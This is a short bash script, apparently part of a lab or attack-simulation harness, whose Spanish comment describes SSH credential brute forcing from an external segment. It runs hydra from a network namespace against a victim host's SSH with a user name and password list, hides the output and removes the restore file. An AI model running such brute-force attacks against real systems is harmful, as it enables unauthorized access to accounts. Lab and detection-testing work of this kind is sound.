#!/usr/bin/env bash
# Fuerza bruta de credenciales SSH desde el segmento externo.
set -euo pipefail
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

cd /tmp
timeout 90 ip netns exec ext hydra -l labuser -P "$CONFIG/passwords.txt" -t 4 -w 3 -f \
  "ssh://$VICTIMA" >/dev/null 2>&1 || true
rm -f /tmp/hydra.restore
